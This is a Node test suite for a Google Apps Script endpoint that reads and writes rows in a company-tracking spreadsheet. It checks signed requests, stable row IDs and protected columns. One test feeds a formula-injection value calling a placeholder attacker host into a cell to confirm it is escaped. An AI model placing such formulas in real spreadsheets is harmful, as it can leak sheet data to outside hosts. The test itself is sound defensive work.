// Runs Code.gs in Node against a small in-memory Sheet.
const assert = require('node:assert');
const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');
const { beforeEach, test } = require('node:test');
const vm = require('node:vm');

const SECRET = 'test-secret';
let grid, script, onFlush;

const sheet = {
  getName: () => 'Companies',
  getLastRow: () => grid.length,
  getLastColumn: () => grid[0].length,
  getMaxRows: () => 1000,
  setFrozenRows() {},
  getRange(row, col, rows = 1, cols = 1) {
    const range = {
      setNumberFormat: () => range,
      setFontWeight: () => range,
      getDisplayValues: () =>
        grid.slice(row - 1, row - 1 + rows).map((r) => r.slice(col - 1, col - 1 + cols)),
      setValues(values) {
        values.forEach((r, i) => (grid[row - 1 + i] = [...r]));
        return range;
      },
      setValue: (value) => (grid[row - 1][col - 1] = value),
    };
    return range;
  },
};

beforeEach(() => {
  grid = [];
  onFlush = () => {};
  const properties = { SHEET_SCRIPT_SECRET: SECRET, SPREADSHEET_ID: 'sheet' };
  script = vm.createContext({
    console,
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (key) => properties[key] }) },
    SpreadsheetApp: { openById: () => ({ getSheetByName: () => sheet }), flush: () => onFlush() },
    ContentService: {
      MimeType: { JSON: 'json' },
      createTextOutput: (text) => ({ setMimeType: () => JSON.parse(text) }),
    },
    Utilities: {
      Charset: { UTF_8: 'utf8' },
      getUuid: () => crypto.randomUUID(),
      // Apps Script returns signed bytes, so the test does too.
      computeHmacSha256Signature: (text, key) => [
        ...new Int8Array(crypto.createHmac('sha256', key).update(text, 'utf8').digest()),
      ],
    },
  });
  vm.runInContext(fs.readFileSync(path.join(__dirname, '../apps_script/Code.gs'), 'utf8'), script);
});

function send(request, { secret = SECRET, age = 0, tamper = (x) => x } = {}) {
  const timestamp = Math.floor(Date.now() / 1000) - age;
  const payload = JSON.stringify(request);
  const signature = crypto.createHmac('sha256', secret).update(`${timestamp}.${payload}`).digest('hex');
  const body = JSON.stringify({ timestamp, payload: tamper(payload), signature });
  return script.doPost({ postData: { contents: body } });
}

const read = () => send({ action: 'read' }).rows;
const addRow = (company, website = '') => grid.push([company, website, ...Array(10).fill('')]);

test('an empty Sheet gets its header row', () => {
  assert.deepEqual(read(), []);
  assert.equal(grid[0][0], 'Company');
  assert.equal(grid[0][11], 'Row ID');
});

test('new rows get an ID once and keep it', () => {
  read();
  addRow('Zoë & Søn', 'zoe.example');
  addRow('');
  const [first, ...rest] = read();
  assert.equal(rest.length, 0);
  assert.match(first['Row ID'], /^[0-9a-f-]{36}$/);
  assert.equal(read()[0]['Row ID'], first['Row ID']);
});

test('a copied row and a made-up ID both get a new ID', () => {
  read();
  addRow('Acme');
  const original = read()[0]['Row ID'];
  grid.push([...grid[1]]);
  addRow('Other');
  grid[3][11] = 'my own id';
  const ids = read().map((row) => row['Row ID']);
  assert.equal(ids[0], original);
  assert.equal(new Set(ids).size, 3);
  assert.ok(!ids.includes('my own id'));
});

test('writing finds the row by ID after the Sheet was sorted', () => {
  read();
  addRow('Beta');
  addRow('Alpha');
  const beta = read()[0]['Row ID'];
  [grid[1], grid[2]] = [grid[2], grid[1]];
  assert.deepEqual(send({ action: 'write', updates: [{ id: beta, values: { Status: 'Queued' } }] }).written, [beta]);
  assert.deepEqual(grid.slice(1).map((r) => [r[0], r[2]]), [['Alpha', ''], ['Beta', 'Queued']]);
});

test('a row that moves during the write is reported, not claimed as written', () => {
  read();
  addRow('Beta');
  addRow('Alpha');
  const beta = read()[0]['Row ID'];
  onFlush = () => ([grid[1], grid[2]] = [grid[2], grid[1]]);
  const reply = send({ action: 'write', updates: [{ id: beta, values: { Status: 'Queued' } }] });
  assert.deepEqual([reply.written, reply.moved], [[], [beta]]);
});

test('a deleted row is reported and reviewer columns cannot be overwritten', () => {
  read();
  addRow('Acme', 'acme.example');
  const id = read()[0]['Row ID'];
  const reply = send({
    action: 'write',
    updates: [{ id: 'gone', values: { Status: 'x' } }, { id, values: { Company: 'Hacked', 'Row ID': 'x' } }],
  });
  assert.deepEqual(reply.missing, ['gone']);
  assert.deepEqual([grid[1][0], grid[1][11]], ['Acme', id]);
});

test('website text cannot become a formula', () => {
  read();
  addRow('Acme');
  const id = read()[0]['Row ID'];
  send({ action: 'write', updates: [{ id, values: { Why: '=IMPORTXML("http://evil.example")' } }] });
  assert.ok(grid[1][5].startsWith("'="));
});

test('unsigned, wrongly signed, old and altered requests are refused', () => {
  const refused = { ok: false, error: 'unauthorized' };
  assert.deepEqual(script.doPost({ postData: { contents: '{"action":"read"}' } }), refused);
  assert.deepEqual(script.doPost({ postData: { contents: 'not json' } }), refused);
  assert.deepEqual(send({ action: 'read' }, { secret: 'wrong' }), refused);
  assert.deepEqual(send({ action: 'read' }, { age: 301 }), refused);
  assert.deepEqual(send({ action: 'read' }, { tamper: () => '{"action":"write","updates":[]}' }), refused);
  assert.equal(grid.length, 0);
});
